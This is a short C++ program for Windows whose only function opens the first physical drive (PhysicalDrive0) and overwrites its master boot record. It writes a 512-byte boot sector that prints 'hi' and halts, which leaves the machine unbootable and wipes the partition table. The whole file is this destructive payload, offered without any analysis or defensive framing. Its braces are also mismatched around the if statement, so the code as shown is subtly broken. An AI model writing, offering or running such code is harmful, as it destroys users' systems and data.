#include <windows.h>
#include <iostream>

unsigned char simple_hi_message[512] = {

    0xB8, 0x01, 0x03, 0xBB, 0x00, 0xB8, 0x8E, 0xDB,

    0xB4, 0x0E, 0xB0, 0x68, 0xCD, 0x10,

    0xB0, 0x69, 0xCD, 0x10,

    0xF4

};

void HI_MBR_Overwrite() {

    simple_hi_message[510] = 0x55;
    simple_hi_message[511] = 0xAA;

    DWORD dwBytesWritten;

    HANDLE hDevice = CreateFileA("\\\\.\\PhysicalDrive0", GENERIC_ALL, 

        FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);

    if (hDevice != INVALID_HANDLE_VALUE) 
        WriteFile(hDevice, simple_hi_message, 512, &dwBytesWritten, NULL);
        CloseHandle(hDevice);

    }

}

int main() {
    HI_MBR_Overwrite();

    return 0;

}